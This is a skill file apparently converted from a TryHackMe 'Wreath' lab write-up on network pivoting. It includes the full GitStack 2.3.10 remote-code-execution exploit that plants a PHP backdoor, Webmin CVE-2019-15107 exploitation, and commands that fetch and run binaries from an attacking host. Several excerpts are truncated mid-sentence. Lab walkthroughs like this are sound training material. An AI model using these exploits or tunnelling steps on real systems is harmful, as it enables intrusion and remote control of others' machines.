---
id: challenge-wreath-0cbc2a
name: Wreath
description: Learn how to pivot through a network by compromising a public facing web machine and tunnelling your traffic to access other machines in Wreath's network. (Streak limitation only for non-subscribed users)
category: web
triggers: [wreath, file_upload, unknown]
tools: [nmap, burpsuite, curl, wget, netcat, socat, python, strings, file, exiftool, wireshark, tcpdump, hashcat, john, openssl, git]
artifacts: [.json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-9fcd7e1c03cb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Wreath

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-9fcd7e1c03cb.json` (`TECH-09F36418F11578E1`)
**Source validation:** `imported`

## When to use

- Wreath
- file_upload
- Unknown

## Steps

### 1. Task 5 Webserver Enumeration

Video As with any attack, we first begin with the enumeration phase. Completing the Nmap room (if you haven't already) will help with this section. Thomas gave us an IP to work with (shown on the Network Panel at the top of the page). Let's start by performing a port scan on the first 15000 ports of this IP. _Note: Here (and in general), it's a good idea to save your scan results to a file so you don't have to re-run the same scan twice._ Answer the questions below How many of the first 15000 po

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Real hackers hack time

### 2. Webserver Exploitation

Video In the previous task we found a vulnerable service[[1]](https://sensorstechforum.com/cve-2019-15107-webmin/)[[2]](https://www.webmin.com/exploit.html) running on the target which will give us the ability to execute commands on the target. The next step would usually be to find an exploit for this vulnerability. There are often exploits available online for known vulnerabilities (and we will cover searching for these in an upcoming task!), however, in this instance, an exploit is provided h

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ git clone https://github.com/MuirlandOracle/CVE-2019-15107 Cloning into 'CVE-2019-15107'... remote: Enumerating objects: 32, done. remote: Counting objects: 100% (32/32), done. remote: Compressing objects: 100% (26/26), done. remote: Total 32 (delta 11), reused 12 (delta 3), pack-reused 0 Receiving objects: 100% (32/32), 19.95 KiB | 1.66 MiB/s, done. Resolving deltas: 100% (11/11), done. ──(witty㉿kali)-[~/Downloads] └─$ cd CVE-2019-15107 && pip3 install -r requi

### 3. Task 9 Pivoting Enumeration

Video As always, enumeration is the key to success. Information is power -- the more we know about our target, the more options we have available to us. As such, our first step when attempting to pivot through a network is to get an idea of what's around us. There are five possible ways to enumerate a network through a compromised host: Address Resolution Protocol (ARP) is responsible for finding the MAC (hardware) address related to a specific IP address. It works by broadcasting an ARP query,

**Expected:** [root@prod-serv ~]# arp -a ip-10-200-84-1.eu-west-1.compute.internal ({target_ip}) at 02:f3:70:5f:3a:e7 [ether] on eth0 [root@prod-serv ~]# ip addr 1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00 inet 127.0.0.1/8 scope host lo valid_lft forever preferred_lft forever inet6 ::1/128 scope host valid_lft forever preferred_lft forever 2: eth0: mtu 9001 qdisc fq_codel state UP group default qlen 1000 link/ether 02:2b:ea:32:5d:c

### 4. Task 11 Pivoting SSH Tunnelling / Port Forwarding

Video The first tool we'll be looking at is none other than the bog-standard SSH client with an OpenSSH server. Using these simple tools, it's possible to create both forward and reverse connections to make SSH "tunnels", allowing us to forward ports, and/or create proxies. Forward Connections Creating a forward (or "local") SSH tunnel can be done from our attacking box when we have SSH access to the target. As such, this technique is much more commonly used against Unix hosts. Linux servers, in

**Expected:** ┌──(witty㉿kali)-[~/Downloads/wreath/.ssh] └─$ ssh-keygen Generating public/private rsa key pair. Enter file in which to save the key (/home/witty/.ssh/id_rsa): /home/witty/Downloads/wreath/.ssh/id_rsa Enter passphrase (empty for no passphrase): Enter same passphrase again: Your identification has been saved in /home/witty/Downloads/wreath/.ssh/id_rsa Your public key has been saved in /home/witty/Downloads/wreath/.ssh/id_rsa.pub The key fingerprint is: SHA256:5VyU8w6c5H0B5zSD6ZIoKF+eMUPn+tevPS8Vb

### 5. Task 12 Pivoting plink.exe

Video Plink.exe is a Windows command line version of the PuTTY SSH client. Now that Windows comes with its own inbuilt SSH client, plink is less useful for modern servers; however, it is still a very useful tool, so we will cover it here. Generally speaking, Windows servers are unlikely to have an SSH server running so our use of Plink tends to be a case of transporting the binary to the target, then using it to create a reverse connection. This would be done with the following command: cmd.exe Documented artifact: ┌──(witty㉿kali)-[~/Downloads/wreath] └─$ sudo apt install putty-tools ┌──(witty㉿kali)-[~/Downloads/wreath] └─$ cd .ssh ┌──(witty㉿kali)-[~/Downloads/wreath/.ssh] └─$ ls id_rsa id_rsa.pub ┌──(witty㉿kali)-[~/Downloads/wreath/.ssh] └─$ puttygen id_rsa -o id_rsa.ppk Enter passphrase to load key: puttygen: error loading `id_rsa': decryption check failed ┌──(witty㉿kali)-[~/Downloads/wreath/.ssh] └─$ puttygen id_rsa -o id_rsa.ppk Enter passphrase to load key: ┌──(witty㉿kali)-[~/Down

### 6. Task 13 Pivoting Socat

Video Socat is not just great for fully stable Linux shells[[1]](https://tryhackme.com/room/introtoshells), it's also superb for port forwarding. The one big disadvantage of socat (aside from the frequent problems people have learning the syntax), is that it is very rarely installed by default on a target. That said, static binaries are easy to find for both Linux and Windows. Bear in mind that the Windows version is unlikely to bypass Antivirus software by default, so custom compilation may be

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ python3 -m http.server 1234 Serving HTTP on 0.0.0.0 port 1234 (http://0.0.0.0:1234/) ... {target_ip} - - [10/Jun/2023 20:40:53] "GET /socat HTTP/1.1" 200 - [root@prod-serv witty]# curl {target_ip}:1234/socat -o /tmp/socat-witty && chmod +x /tmp/witty % Total % Received % Xferd Average Speed Time Time Time Current Dload Upload Total Spent Left Speed 100 366k 100 366k 0 0 295k 0 0:00:01 0:00:01 --:--:-- 295k [root@prod-serv tmp]# mv socat-witty witty/ [root@prod-s

### 7. Task 14 Pivoting Chisel

Video Chisel is an awesome tool which can be used to quickly and easily set up a tunnelled proxy or port forward through a compromised system, regardless of whether you have SSH access or not. It's written in Golang and can be easily compiled for any system (with static release binaries for Linux and Windows provided). In many ways it provides the same functionality as the standard SSH proxying / port forwarding we covered earlier; however, the fact it doesn't require SSH access on the compromis

**Expected:** ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ cp /home/witty/Downloads/chisel . ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ scp -i wreath_idrsa chisel root@{target_ip}:/tmp/chisel-witty chisel 100% 8545KB 820.6KB/s 00:10 ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ ./chisel server -p 1337 --reverse & [1] 936723 2023/06/10 22:39:30 server: Reverse tunnelling enabled 2023/06/10 22:39:30 server: Fingerprint LvQhUQwVMl89pB90mvhSGlvc9SQ0QdiRMW6LLr3Vyy4= ┌──(witty㉿kali)-[~/Downloads/CVE-20

### 8. Task 15 Pivoting sshuttle

Video Finally, let's take a look at our last tool of this section: sshuttle. This tool is quite different from the others we have covered so far. It doesn't perform a port forward, and the proxy it creates is nothing like the ones we have already seen. Instead it uses an SSH connection to create a tunnelled proxy that acts like a new interface. In short, it simulates a VPN, allowing us to route our traffic through the proxy _without the use of proxychains_ (or an equivalent). We can just directl Documented artifact: like using in Holo network ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ sshuttle -r root@{target_ip} --ssh-cmd "ssh -i wreath_idrsa" {target_ip}/24 -x {target_ip} c : Connected to server.

### 9. Task 17 Git Server Enumeration

Video It's time to put your newfound knowledge to the test! Download a static nmap binary. Rename it to nmap-USERNAME, substituting in your own TryHackMe username. Finally, upload it to the target in a manner of your choosing. For example, with a Python webserver:- On Kali (inside the directory containing your Nmap binary): sudo python3 -m http.server 80 Then, on the target: curl ATTACKING_IP/nmap-USERNAME -o /tmp/nmap-USERNAME && chmod +x /tmp/nmap-USERNAME Now use the binary to scan the networ

**Expected:** ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ cp /home/witty/Downloads/nmap . ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ python3 -m http.server 1234 Serving HTTP on 0.0.0.0 port 1234 (http://0.0.0.0:1234/) ... {target_ip} - - [10/Jun/2023 23:39:03] "GET /nmap HTTP/1.1" 200 - [root@prod-serv tmp]# curl http://{target_ip}:1234/nmap -o nmap_witty [root@prod-serv tmp]# chmod +x nmap_witty [root@prod-serv tmp]# ./nmap_witty -sn {target_ip}-255 -oN scan-witty Starting Nmap 6.49BETA1 ( http://

### 10. Task 18 Git Server Pivoting

Video Thinking about the interesting service on the next target that we discovered in the previous task, pick a pivoting technique and use it to connect to this service, using the web browser on your attacking machine! As a word of advice: sshuttle is highly recommended for creating an initial access point into the rest of the network. This is because the firewall on the CentOS target will prove problematic with some of the techniques shown here. We will learn how to mitigate against this later Documented artifact: ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ sshuttle -r root@{target_ip} --ssh-cmd "ssh -i wreath_idrsa" {target_ip}/24 -x {target_ip} c : Connected to server. http://{target_ip}/gitstack/ admin:admin Your username and password didn't match. Please try again. ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ searchsploit gitstack ----------------------------------------- --------------------------------- Exploit Title | Path ----------------------------------------- ----

**Expected:** shown here.

### 11. Task 19 Git Server Code Review

Video In the previous task we found an exploit that might work against the service running on the second server. Make a copy of this exploit in your local directory using the command: searchsploit -m EDBID Unfortunately, the local exploit copies stored by searchsploit use DOS line endings, which can cause problems in scripts when executed on Linux: Before we can use the exploit, we must convert these into Linux line endings using the dos2unix tool: dos2unix ./EDBID.py This can also be done manua

```bash
┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107]
└─$ searchsploit -m 43777.py
  Exploit: GitStack 2.3.10 - Remote Code Execution
      URL: https://www.exploit-db.com/exploits/43777
     Path: /usr/share/exploitdb/exploits/php/webapps/43777.py
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /home/witty/Downloads/CVE-2019-15107/43777.py

┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107]
└─$ chmod +x 43777.py             
                                                                           
┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107]
└─$ ./43777.py                       
import-im6.q16: attempt to perform an operation not allowed by the security policy `PS' @ error/constitute.c/IsCoderAuthorized/421.
./43777.py: 18: from: not found
import-im6.q16: attempt to perform an operation not allowed by the security policy `PS' @ error/constitute.c/IsCoderAuthorized/421.
import-im6.q16: attempt to perform an operation not allowed by the security policy `PS' @ error/constitute.c/IsCoderAuthorized/421.
Object "=" is unknown, try "ip help".
./43777.py: 25: =: not found
./43777.py: 27: repository: not found
./43777.py: 28: username: not found
./43777.py: 29: password: not found
./43777.py: 30: csrf_token: not found
./43777.py: 32: user_list: not found
Warning: unknown mime-type for "[+] Get user list" -- using "application/octet-stream"
Error: no such file "[+] Get user list"
./43777.py: 35: try:: not found
./43777.py: 36: Syntax error: "(" unexpected
                                                                           
┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107]
└─$ dos2unix 43777.py                                                  
dos2unix: converting file 43777.py to Unix format...

┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107]
└─$ sed -i 's/\r//' ./43777.py 

# Exploit: GitStack 2.3.10 Unauthenticated Remote Code Execution
# Date: 18.01.2018
# Software Link: https://gitstack.com/
# Exploit Author: Kacper Szurek
# Contact: https://twitter.com/KacperSzurek
# Website: https://security.szurek.pl/
# Category: remote
#
#1. Description
#
#$_SERVER['PHP_AUTH_PW'] is directly passed to exec function.
#
#https://security.szurek.pl/gitstack-2310-unauthenticated-rce.html
#
#2. Proof of Concept
#
import requests
from requests.auth import HTTPBasicAuth
import os
import sys

ip = '{target_ip}'

# What command you want to execute
command = "whoami"

repository = 'rce'
username = 'rce'
password = 'rce'
csrf_token = 'token'

user_list = []

print "[+] Get user list"
try:
	r = requests.get("http://{}/rest/user/".format(ip))
	user_list = r.json()
	user_list.remove('everyone')
except:
	pass

if len(user_list) > 0:
	username = user_list[0]
	print "[+] Found user {}".format(username)
else:
	r = requests.post("http://{}/rest/user/".format(ip), data={'username' : username, 'password' : password})
	print "[+] Create user"

	if not "User created" in r.text and not "User already exist" in r.text:
		print "[-] Cannot create user"
		os._exit(0)

r = requests.get("http://{}/rest/settings/general/webinterface/".format(ip))
if "true" in r.text:
	print "[+] Web repository already enabled"
else:
	print "[+] Enable web repository"
	r = requests.put("http://{}/rest/settings/general/webinterface/".format(ip), data='{"enabled" : "true"}')
	if not "Web interface successfully enabled" in r.text:
		print "[-] Cannot enable web interface"
		os._exit(0)

print "[+] Get repositories list"
r = requests.get("http://{}/rest/repository/".format(ip))
repository_list = r.json()

if len(repository_list) > 0:
	repository = repository_list[0]['name']
	print "[+] Found repository {}".format(repository)
else:
	print "[+] Create repository"

	r = requests.post("http://{}/rest/repository/".format(ip), cookies={'csrftoken' : csrf_token}, data={'name' : repository, 'csrfmiddlewaretoken' : csrf_token})
	if not "The repository has been successfully created" in r.text and not "Repository already exist" in r.text:
		print "[-] Cannot create repository"
		os._exit(0)

print "[+] Add user to repository"
r = requests.post("http://{}/rest/repository/{}/user/{}/".format(ip, repository, username))

if not "added to" in r.text and not "has already" in r.text:
	print "[-] Cannot add user to repository"
	os._exit(0)

print "[+] Disable access for anyone"
r = requests.delete("http://{}/rest/repository/{}/user/{}/".format(ip, repository, "everyone"))

if not "everyone removed from rce" in r.text and not "not in list" in r.text:
	print "[-] Cannot remove access for anyone"
	os._exit(0)

print "[+] Create backdoor in PHP"
r = requests.get('http://{}/web/index.php?p={}.git&a=summary'.format(ip, repository), auth=HTTPBasicAuth(username, 'p && echo "" > c:\GitStack\gitphp\exploit.php'))
print r.text.encode(sys.stdout.encoding, errors='replace')

print "[+] Execute command"
r = requests.post("http://{}/web/exploit.php".format(ip), data={'a' : command})
print r.text.encode(sys.stdout.encoding, errors='replace')

┌──(wit
```

### 12. Task 20 Git Server Exploitation

Video In the previous task we had a look through the source code of the exploit we found, identified the lines which needed to be updated, then made the necessary changes. It is now time to run the exploit! Success! Not only did the exploit work perfectly, it gave us command execution as NT AUTHORITY\SYSTEM, the highest ranking local account on a Windows target. From here we want to obtain a full reverse shell. We have two options for this: 1. We could change the command in the exploit and re-ru

**Expected:** ┌──(witty㉿kali)-[~/Downloads/CVE-2019-15107] └─$ ./43777.py [+] Get user list [+] Found user twreath [+] Web repository already enabled [+] Get repositories list [+] Found repository Website [+] Add user to repository [+] Disable access for anyone [+] Create backdoor in PHP Your GitStack credentials were not entered correcly. Please ask your GitStack administrator to give you a username/password and give you access to this repository. Note : You have to enter the credentials of a user which has 

## Placeholders to review

`CVE`, `PHP_AUTH_PW`, `PHP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
